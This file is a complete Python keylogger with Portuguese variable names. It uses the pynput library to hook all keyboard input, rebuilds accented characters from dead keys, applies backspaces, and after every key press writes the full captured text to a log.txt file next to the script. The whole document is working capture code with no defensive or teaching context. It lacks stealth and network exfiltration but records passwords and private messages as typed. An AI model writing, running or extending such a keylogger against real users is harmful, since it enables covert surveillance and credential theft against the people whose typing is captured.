from pathlib import Path
from pynput import keyboard

LOG_PATH = Path(__file__).resolve().parent / "log.txt"

IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_l,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.alt_gr,
    keyboard.Key.cmd,
    keyboard.Key.cmd_r,
    keyboard.Key.caps_lock,
}

DEAD_KEYS = {
    "´": {"a": "á", "e": "é", "i": "í", "o": "ó", "u": "ú", "A": "Á", "E": "É", "I": "Í", "O": "Ó", "U": "Ú"},
    "~": {"a": "ã", "o": "õ", "n": "ñ", "A": "Ã", "O": "Õ", "N": "Ñ"},
    "^": {"a": "â", "e": "ê", "o": "ô", "A": "Â", "E": "Ê", "O": "Ô"},
    "`": {"a": "à", "A": "À"},
}

listener = None
buffer = []
pendente = None


def salvar_log():
    LOG_PATH.write_text("".join(buffer), encoding="utf-8")


def on_press(key):
    global pendente
    raw_vk = getattr(key, "vk", None)
    canonical_key = listener.canonical(key) if listener is not None else key

    if key in IGNORAR or canonical_key in IGNORAR:
        return

    if key == keyboard.Key.space or canonical_key == keyboard.Key.space or raw_vk == 32:
        if pendente:
            buffer.append(pendente)
            pendente = None
        buffer.append(" ")
    elif key == keyboard.Key.enter or canonical_key == keyboard.Key.enter or raw_vk == 13:
        if pendente:
            buffer.append(pendente)
            pendente = None
        buffer.append("\n")
    elif key == keyboard.Key.tab or canonical_key == keyboard.Key.tab or raw_vk == 9:
        buffer.append("\t")
    elif key == keyboard.Key.backspace or canonical_key == keyboard.Key.backspace or raw_vk == 8:
        if pendente:
            pendente = None
        elif buffer:
            buffer.pop()
    elif key == keyboard.Key.esc or canonical_key == keyboard.Key.esc or raw_vk == 27:
        buffer.append("[ESC]")
    else:
        char = getattr(key, "char", None) or getattr(canonical_key, "char", None)
        if char is None or not char.isprintable() or ord(char) < 32:
            return

        if pendente:
            if char in DEAD_KEYS[pendente]:
                buffer.append(DEAD_KEYS[pendente][char])
                pendente = None
            else:
                buffer.append(pendente)
                pendente = char if char in DEAD_KEYS else None
                if pendente is None:
                    buffer.append(char)
        elif char in DEAD_KEYS:
            pendente = char
        else:
            buffer.append(char)

    salvar_log()


with keyboard.Listener(on_press=on_press) as active_listener:
    listener = active_listener
    listener.join()
